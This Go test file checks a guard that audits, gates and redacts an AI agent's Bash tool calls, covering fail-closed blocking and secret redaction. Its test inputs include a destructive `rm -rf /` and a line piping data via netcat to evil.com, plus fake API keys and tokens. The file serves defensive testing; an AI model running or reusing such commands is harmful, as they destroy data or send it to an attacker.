package guard

import (
	"context"
	"encoding/json"
	"errors"
	"strings"
	"sync"
	"testing"
	"unicode/utf8"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/intercept"
	"github.com/Autumn-27/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

func TestApplyInterceptFailClosedOnLogError(t *testing.T) {
	dsn, _, err := db.DSN()
	if err != nil {
		t.Skip("no test database configured")
	}
	adminDB, err := db.Open(dsn)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = adminDB.Close() })

	allowRule, err := adminDB.CreateInterceptRule("Synthetic FailClosed Allow", "tool_input", "string", "ALLOW_FAIL_CLOSED_SENTINEL", "allow", "allow sentinel", 9999, true, false, 60, "deny")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = adminDB.DeleteInterceptRule(allowRule.ID) })

	denyRule, err := adminDB.CreateInterceptRule("Synthetic FailClosed Deny", "tool_input", "string", "DENY_FAIL_CLOSED_SENTINEL", "deny", "deny sentinel", 9998, true, false, 60, "deny")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = adminDB.DeleteInterceptRule(denyRule.ID) })

	// Use a dedicated DB handle for the interceptor so we can close it after
	// warming the rule cache to inject a deterministic CreateDecidedIntercept failure.
	icDB, err := db.Open(dsn)
	if err != nil {
		t.Fatal(err)
	}
	ic := intercept.New(icDB)
	if !ic.IsToolEnabled("Bash") {
		t.Fatal("expected Bash to be enabled for intercept")
	}
	if dec, ok := ic.Match("Bash", []byte(`{"command":"echo ALLOW_FAIL_CLOSED_SENTINEL"}`)); !ok || dec.Action != "allow" {
		t.Fatalf("expected allow rule match, got ok=%t dec=%+v", ok, dec)
	}
	if err := icDB.Close(); err != nil {
		t.Fatal(err)
	}

	store := newMemAuditStore()
	g := NewWithOptions(Options{Interceptor: ic, Store: store})

	// Allow decision must fail closed (block) when audit persistence fails,
	// while preserving Guard's AuditStore persistence and default secret redaction.
	allowInput, _ := json.Marshal(map[string]string{"command": "echo ALLOW_FAIL_CLOSED_SENTINEL TOKEN=super_secret_allow_123"})
	blocked, msg, _ := g.Hooks().PreToolUse(context.Background(), "Bash", allowInput)
	if !blocked {
		t.Fatal("expected allow decision to fail closed and block when audit log persistence fails")
	}
	if !strings.Contains(msg, "ARTEX 平台管控") {
		t.Fatalf("expected platform governance block message, got %q", msg)
	}

	// Deny decision must remain blocked even when audit persistence fails.
	denyInput, _ := json.Marshal(map[string]string{"command": "echo DENY_FAIL_CLOSED_SENTINEL TOKEN=super_secret_deny_456"})
	blocked, msg, _ = g.Hooks().PreToolUse(context.Background(), "Bash", denyInput)
	if !blocked {
		t.Fatal("expected deny decision to remain blocked when audit log persistence fails")
	}
	if !strings.Contains(msg, "deny sentinel") {
		t.Fatalf("expected deny rule message, got %q", msg)
	}

	// Verify AuditStore persisted both calls and block records with default secret redaction.
	entries, _, err := g.AuditPage(10, 0)
	if err != nil {
		t.Fatalf("AuditPage: %v", err)
	}
	if len(entries) != 4 {
		t.Fatalf("expected 4 audit entries (allow+block for each call), got %d: %+v", len(entries), entries)
	}
	if entries[0].Action != "allow" || strings.Contains(entries[0].Command, "super_secret_allow_123") || !strings.Contains(entries[0].Command, "TOKEN=[REDACTED]") {
		t.Fatalf("expected redacted allow audit entry, got %+v", entries[0])
	}
	if entries[1].Action != "block" || !strings.Contains(entries[1].Reason, "审批审计日志写入失败") {
		t.Fatalf("expected fail-closed block audit entry, got %+v", entries[1])
	}
	if entries[2].Action != "allow" || strings.Contains(entries[2].Command, "super_secret_deny_456") || !strings.Contains(entries[2].Command, "TOKEN=[REDACTED]") {
		t.Fatalf("expected redacted deny-path audit entry, got %+v", entries[2])
	}
	if entries[3].Action != "block" || !strings.Contains(entries[3].Reason, "deny sentinel") {
		t.Fatalf("expected deny block audit entry, got %+v", entries[3])
	}
}

type memAuditStore struct {
	mu          sync.Mutex
	nextID      int64
	entries     []AuditEntry
	attrib      map[string]int
	appendErr   error
	attribErr   error
	listErr     error
	loadAttrErr error
}

func newMemAuditStore() *memAuditStore {
	return &memAuditStore{attrib: map[string]int{}}
}

func (s *memAuditStore) AppendAudit(entry AuditEntry) (int64, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.appendErr != nil {
		return 0, s.appendErr
	}
	s.nextID++
	entry.ID = s.nextID
	s.entries = append(s.entries, entry)
	return entry.ID, nil
}

func (s *memAuditStore) IncrementAttribution(class string) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.attribErr != nil {
		return s.attribErr
	}
	s.attrib[class]++
	return nil
}

func (s *memAuditStore) ListAudit(limit int, beforeID int64) ([]AuditEntry, bool, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.listErr != nil {
		return nil, false, s.listErr
	}
	var filtered []AuditEntry
	for _, e := range s.entries {
		if beforeID > 0 && e.ID >= beforeID {
			continue
		}
		filtered = append(filtered, e)
	}
	hasMore := false
	if limit > 0 && len(filtered) > limit {
		hasMore = true
		filtered = filtered[len(filtered)-limit:]
	}
	out := make([]AuditEntry, len(filtered))
	copy(out, filtered)
	return out, hasMore, nil
}

func (s *memAuditStore) LoadAttributions() (map[string]int, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.loadAttrErr != nil {
		return nil, s.loadAttrErr
	}
	out := make(map[string]int, len(s.attrib))
	for k, v := range s.attrib {
		out[k] = v
	}
	return out, nil
}

func TestGuardPersistsToAuditStoreAndSurvivesReload(t *testing.T) {
	store := newMemAuditStore()
	g := NewWithOptions(Options{Store: store})

	in, _ := json.Marshal(map[string]string{"command": "echo hello"})
	if b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", in); b {
		t.Fatal("expected passthrough")
	}
	g.Hooks().PostToolUse(context.Background(), "Bash", in, []byte("ok output"), false)
	g.Hooks().PostToolUse(context.Background(), "Bash", in, []byte("HTTP 403 Forbidden by WAF"), true)
	g.Hooks().PostToolUse(context.Background(), "Bash", in, []byte("command failed"), true)

	// Simulate a restart by constructing a brand new Guard backed by the same store.
	reloaded := NewWithOptions(Options{Store: store})
	entries, hasMore, err := reloaded.AuditPage(10, 0)
	if err != nil {
		t.Fatalf("AuditPage: %v", err)
	}
	if hasMore {
		t.Fatal("expected hasMore=false")
	}
	if len(entries) != 1 || entries[0].ID != 1 || entries[0].Command != "echo hello" || entries[0].Action != "allow" {
		t.Fatalf("unexpected reloaded entries: %+v", entries)
	}
	attrib := reloaded.Attributions()
	if attrib["ok"] != 1 || attrib["blocked"] != 1 || attrib["error"] != 1 {
		t.Fatalf("unexpected reloaded attributions: %v", attrib)
	}
}

func TestGuardStoreWriteErrorsDoNotCrashOrAlterExecution(t *testing.T) {
	store := newMemAuditStore()
	store.appendErr = errors.New("db write timeout")
	store.attribErr = errors.New("db write timeout")
	store.listErr = errors.New("db read timeout")
	store.loadAttrErr = errors.New("db read timeout")

	g := NewWithOptions(Options{Store: store})
	in, _ := json.Marshal(map[string]string{"command": "ls -la"})
	if b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", in); b {
		t.Fatal("store error must not block tool execution")
	}
	g.Hooks().PostToolUse(context.Background(), "Bash", in, []byte("done"), false)

	// Audit() and Attributions() fall back to in-memory state when store reads fail.
	if got := g.Audit(); len(got) != 1 || got[0].Command != "ls -la" {
		t.Fatalf("expected in-memory audit fallback, got %+v", got)
	}
	if got := g.Attributions(); got["ok"] != 1 {
		t.Fatalf("expected in-memory attribution fallback ok=1, got %v", got)
	}
}

func TestSanitizeCommandRedactsSecretsAndBoundsLength(t *testing.T) {
	cases := []struct {
		name      string
		cmd       string
		forbidden []string
		mustKeep  []string
	}{
		{
			name:      "bearer_and_jwt",
			cmd:       `curl -H "Authorization: Bearer super_secret_token_12345" https://api.example.test/?token=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.signaturepart12345`,
			forbidden: []string{"super_secret_token_12345", "signaturepart12345"},
			mustKeep:  []string{"curl", "Bearer [REDACTED]", "https://api.example.test/"},
		},
		{
			name:      "env_and_url_userinfo",
			cmd:       `PGPASSWORD="myDbSecret99" psql postgres://admin:dbPass123@127.0.0.1:5432/artex`,
			forbidden: []string{"myDbSecret99", "dbPass123"},
			mustKeep:  []string{"PGPASSWORD=[REDACTED]", "postgres://admin:[REDACTED]@127.0.0.1:5432/artex"},
		},
		{
			name:      "cli_flags_and_known_tokens",
			cmd:       `mycli --api-key=sk-proj-abcdefghijklmnopqrstuvwxyz1234 --password secretpass -u alice:wonderland https://example.test`,
			forbidden: []string{"sk-proj-abcdefghijklmnopqrstuvwxyz1234", "secretpass", "wonderland"},
			mustKeep:  []string{"mycli", "--api-key=[REDACTED]", "--password [REDACTED]", "-u alice:[REDACTED]"},
		},
		{
			name:      "github_aws_and_nul",
			cmd:       "export AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE GITHUB_TOKEN=ghp_1234567890abcdefghijklmnop\x00 && echo ok",
			forbidden: []string{"AKIAIOSFODNN7EXAMPLE", "ghp_1234567890abcdefghijklmnop", "\x00"},
			mustKeep:  []string{"[REDACTED]", "echo ok"},
		},
		{
			name: "consolidated_provider_tokens",
			cmd:  "echo sk-1234567890abcdef1234 sk-ant-api03-abcdefghijklmno sk-proj-abcdef1234567890 ASIAIOSFODNN7EXAMPLE AIzaSyDaGmWKa4JsXZ-HjGw7ISLn_3namBGewQe pk_live_1234567890abcdef done",
			forbidden: []string{
				"sk-1234567890abcdef1234",
				"sk-ant-api03-abcdefghijklmno",
				"sk-proj-abcdef1234567890",
				"ASIAIOSFODNN7EXAMPLE",
				"AIzaSyDaGmWKa4JsXZ-HjGw7ISLn_3namBGewQe",
				"pk_live_1234567890abcdef",
			},
			mustKeep: []string{"echo [REDACTED]", "done"},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := SanitizeCommand(tc.cmd, DefaultMaxCommandLen, true)
			for _, bad := range tc.forbidden {
				if strings.Contains(got, bad) {
					t.Errorf("sanitized command leaked %q: %s", bad, got)
				}
			}
			for _, keep := range tc.mustKeep {
				if !strings.Contains(got, keep) {
					t.Errorf("sanitized command missing %q: %s", keep, got)
				}
			}
		})
	}

	// Length bound with multi-byte UTF-8 characters must stay valid UTF-8 and <= maxLen.
	longCmd := strings.Repeat("测试命令", 40)
	bounded := SanitizeCommand(longCmd, 64, true)
	if len(bounded) > 64 {
		t.Fatalf("bounded length %d exceeds 64: %q", len(bounded), bounded)
	}
	if !utf8.ValidString(bounded) {
		t.Fatalf("bounded string is not valid UTF-8: %q", bounded)
	}
	if !strings.HasSuffix(bounded, truncatedSuffix) {
		t.Fatalf("expected truncated suffix, got %q", bounded)
	}

	// Redaction can be disabled via Guard Options while still applying length bounds.
	redactOff := false
	store := newMemAuditStore()
	g := NewWithOptions(Options{Store: store, MaxCommandLen: 48, RedactSecrets: &redactOff})
	in, _ := json.Marshal(map[string]string{"command": "TOKEN=visible_when_disabled " + strings.Repeat("x", 50)})
	g.Hooks().PreToolUse(context.Background(), "Bash", in)
	entries, _, err := g.AuditPage(10, 0)
	if err != nil || len(entries) != 1 {
		t.Fatalf("AuditPage: err=%v entries=%v", err, entries)
	}
	if !strings.Contains(entries[0].Command, "visible_when_disabled") {
		t.Fatalf("expected redaction disabled, got %q", entries[0].Command)
	}
	if len(entries[0].Command) > 48 {
		t.Fatalf("expected max len 48, got %d (%q)", len(entries[0].Command), entries[0].Command)
	}
}

var _ = hook.PreToolUse
